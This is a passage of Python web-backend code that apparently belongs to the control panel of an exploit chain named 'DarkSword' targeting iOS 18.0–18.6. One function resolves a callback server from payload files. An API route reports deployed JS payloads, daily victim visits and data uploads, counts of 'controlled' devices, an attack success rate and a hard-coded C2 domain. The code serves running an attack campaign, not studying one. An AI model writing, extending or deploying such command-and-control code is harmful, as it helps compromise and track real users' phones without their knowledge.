                host = m.group(1)
                server = host if host.startswith(("http://", "https://")) else "https://" + host
        if local and server:
            break
    if local:
        return local.rstrip("/")
    if server:
        return server.rstrip("/")
    for fname in files:
        try:
            with open(os.path.join(_PE_DIR, fname), encoding="utf-8", errors="replace") as fh:
                m = pat_siyu.search(fh.read())
        except Exception:
            continue
        if m:
            return m.group(1).rstrip("/")
    return ""


@router.get("/api/v2/chains/darksword/stats")
def darksword_stats():
    """DarkSword 链状态摘要"""
    from app.models.runtime_log import RuntimeLog
    from app.models.device import Device
    from datetime import datetime
    from sqlalchemy import func, and_
    from app.utils.response import success as _success

    pe_files = 0
    pe_file_list = []
    if os.path.isdir(_PE_DIR):
        pe_file_list = [f for f in os.listdir(_PE_DIR) if f.endswith(".js")]
        pe_files = len(pe_file_list)

    today_start = datetime.utcnow().replace(hour=0, minute=0, second=0, microsecond=0)
    today_hits = 0
    today_uploads = 0
    controlled_count = 0
    try:
        db = SessionLocal()
        today_hits = db.query(func.count(RuntimeLog.id)).filter(
            and_(
                RuntimeLog.module == "DarkSword",
                RuntimeLog.step == DS_VISIT,
                RuntimeLog.created_at >= today_start,
            )
        ).scalar() or 0
        today_uploads = db.query(func.count(RuntimeLog.id)).filter(
            and_(
                RuntimeLog.module == "DarkSword",
                RuntimeLog.step == DS_STATS_UPLOAD,
                RuntimeLog.created_at >= today_start,
            )
        ).scalar() or 0
        controlled_count = db.query(func.count(Device.id)).filter(
            Device.is_controlled == True, Device.jbsdk_version == "DarkSword-PE"
        ).scalar() or 0
        db.close()
    except Exception:
        pass

    return _success(data={
        "chain": "DarkSword",
        "status": "running" if pe_files > 0 else "not_deployed",
        "ios_range": "iOS 18.0 ~ 18.6",
        "pe_files": pe_file_list[:10],
        "today_hits": today_hits,
        "today_uploads": today_uploads,
        "today_attacks": controlled_count,
        "controlled_count": controlled_count,
        "success_rate": round(today_uploads / today_hits * 100, 1) if today_hits > 0 else 0,
        "payload_path": f"/static/pe/ ({pe_files} 个 JS 文件)" if pe_files else "未部署",
        "callback_domain": _resolve_darksword_callback_domain() or "c2.jqk8y60zbwbsw8v.icu",
        "marker_file": "DarkSword-PE",
    })
